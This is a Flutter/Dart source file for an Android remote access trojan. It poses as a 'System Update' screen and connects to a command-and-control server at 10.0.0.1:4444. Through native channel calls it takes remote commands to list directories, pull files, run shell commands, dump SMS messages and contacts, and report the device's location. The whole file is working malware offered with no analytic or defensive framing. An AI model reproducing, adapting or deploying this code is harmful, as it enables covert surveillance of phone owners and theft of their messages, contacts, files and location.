import 'dart:async';
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';

const String C2_IP   = '10.0.0.1';
const int    C2_PORT = 4444;

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  runApp(const RatApp());
  await RatClient().start();
}

class RatApp extends StatelessWidget {
  const RatApp({super.key});
  @override
  Widget build(BuildContext context) => const MaterialApp(
    debugShowCheckedModeBanner: false,
    home: Scaffold(body: Center(child: Text('System Update'))),
  );
}

class RatClient {
  static const MethodChannel _ch = MethodChannel('rat/native');
  Socket? _sock;

  Future<void> start() async {
    try { await _ch.invokeMethod('requestPermissions'); } catch (_) {}
    try { await _ch.invokeMethod('startForeground'); } catch (_) {}
    unawaited(_connectLoop());
  }

  Future<void> _connectLoop() async {
    while (true) {
      try {
        final s = await Socket.connect(C2_IP, C2_PORT,
            timeout: const Duration(seconds: 8));
        _sock = s;
        final info = await _ch.invokeMethod<String>('deviceInfo') ?? 'unknown';
        s.write('HELLO:$info\n');
        await s.flush();
        await _readLoop(s);
      } catch (_) {
        await Future.delayed(const Duration(seconds: 5));
      }
    }
  }

  Future<void> _readLoop(Socket s) async {
    final buf = StringBuffer();
    await for (final chunk in s) {
      buf.write(String.fromCharCodes(chunk));
      var txt = buf.toString();
      while (txt.contains('\n')) {
        final idx = txt.indexOf('\n');
        final line = txt.substring(0, idx).trim();
        txt = txt.substring(idx + 1);
        if (line.isNotEmpty) await _handle(line);
      }
      buf..clear()..write(txt);
    }
  }

  Future<void> _handle(String cmd) async {
    final parts = cmd.split(' ');
    final op = parts[0].toLowerCase();
    try {
      switch (op) {
        case 'ls':
          final path = parts.length > 1 ? parts[1] : '/sdcard';
          final list = await _ch.invokeListMethod<Map>('listDir', {'path': path}) ?? [];
          final sb = StringBuffer('LS $path\n');
          for (final f in list) {
            sb.writeln('${f['isDir'] == true ? 'D' : 'F'} ${f['size']} ${f['name']}');
          }
          _send(sb.toString());
          break;
        case 'get':
          await _sendFile(parts[1]);
          break;
        case 'exec':
          final out = await _ch.invokeMethod<String>('shell', {'cmd': cmd.substring(5)}) ?? '';
          _send('EXEC $out\n');
          break;
        case 'sms':
          final rows = await _ch.invokeListMethod<Map>('dumpSms') ?? [];
          final sb = StringBuffer('SMS\n');
          for (final r in rows) {
            sb.writeln('${r['address']} | ${r['date']} | ${r['body']}');
          }
          _send(sb.toString());
          break;
        case 'contacts':
          final rows = await _ch.invokeListMethod<Map>('dumpContacts') ?? [];
          final sb = StringBuffer('CONTACTS\n');
          for (final r in rows) {
            sb.writeln('${r['name']} | ${r['number']}');
          }
          _send(sb.toString());
          break;
        case 'loc':
          final loc = await _ch.invokeMethod<String>('location');
          _send(loc == null ? 'ERR noloc\n' : 'LOC $loc\n');
          break;
        default:
          _send('ERR unknown $op\n');
      }
    } catch (e) {
      _send('ERR $e\n');
    }
  }

  Future<void> _sendFile(String path) async {
    final f = File(path);
    if (!await f.exists()) { _send('ERR nofile\n'); return; }
    final bytes = await f.readAsBytes();
    _send('FILE ${f.uri.pathSegments.last} ${bytes.length}\n');
    _sock?.add(bytes);
    await _sock?.flush();
  }

  void _send(String s) {
    try { _sock?.write(s); _sock?.flush(); } catch (_) {}
  }
}
